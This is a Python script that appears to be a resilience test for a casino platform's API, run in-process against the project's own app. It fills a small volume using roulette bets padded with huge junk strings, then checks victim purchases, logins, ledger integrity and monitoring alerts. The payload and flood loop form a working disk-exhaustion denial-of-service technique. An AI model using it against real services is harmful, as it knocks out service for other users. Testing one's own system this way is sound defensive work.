# fills a small tmpfs through the API with one free account; needs MNT = mounted small volume
from common import *
import sys, shutil, sqlite3
from fastapi.testclient import TestClient; from casino.api import create_app
m=Path(sys.argv[1])/"data"; P=Platform(m,config=Config(two_person=False,signups_per_hour=999)); c=TestClient(create_app(P),raise_server_exceptions=False)
def su(u): r=c.post("/api/signup",json={"username":u,"password":"correct-horse-1","name":"A","dob":"1990-01-01","jurisdiction":"US-SWEEPS","state":"TX"}); return r
a=su("attack01").json(); v=su("victim01").json(); ha={"Authorization":"Bearer "+a["token"]}; hv={"Authorization":"Bearer "+v["token"]}
n=0
while True:
    r=c.post("/api/play",json={"game_id":"roulette","stake":100,"coin":"GC","params":{"bets":[{"type":"red","amount":100,"x":"A"*900_000}]}},headers=ha); n+=1
    if r.status_code!=201 or n>400: break
print("attacker rounds until failure:",n,"status",r.status_code,"free bytes",shutil.disk_usage(m).free)
play=lambda: c.post("/api/play",json={"game_id":"coin-flip","stake":100,"coin":"GC","params":{"pick":"heads"}},headers=hv).status_code
print("victim plays:",[play() for _ in range(5)]); print("victim purchase:",c.post("/api/store/purchase",json={"package_id":"p499","idempotency_key":"k"},headers=hv).status_code); print("victim redeem/login:",c.post("/api/login",json={"username":"victim01","password":"correct-horse-1"}).status_code,"signup",su("other001").status_code,"healthz",c.get("/healthz").status_code)
print("psp charged for the victim:",P.conn.execute("SELECT COUNT(*) FROM psp_ledger").fetchone()[0],"purchases",[tuple(r) for r in P.conn.execute("SELECT status FROM sweeps_purchases")])
print("ledger intact:",P.wallet.verify_chain(),P.wallet.trial_balance(),"integrity",P.conn.execute("PRAGMA integrity_check").fetchone()[0],"outbox waiting",P.conn.execute("SELECT COUNT(*) FROM outbox").fetchone()[0])
k=0; last=201
while k<20000:
    r=c.post("/api/play",json={"game_id":"coin-flip","stake":100,"coin":"GC","params":{"pick":"heads"}},headers=hv); k+=1
    if r.status_code>=500: break
    P.play_limiter._hits.clear()
print("small plays that still worked after the volume was full:",k-1,"then status",r.status_code,"| 5 more:",[play() for _ in range(5)],"| login",c.post("/api/login",json={"username":"victim01","password":"correct-horse-1"}).status_code,"| outbox",P.conn.execute("SELECT COUNT(*) FROM outbox").fetchone()[0],"| ledger",P.wallet.verify_chain(),P.wallet.trial_balance())
a=P.monitor.run_once()["alerts"]; print("alerts:",[x["key"] for x in a])
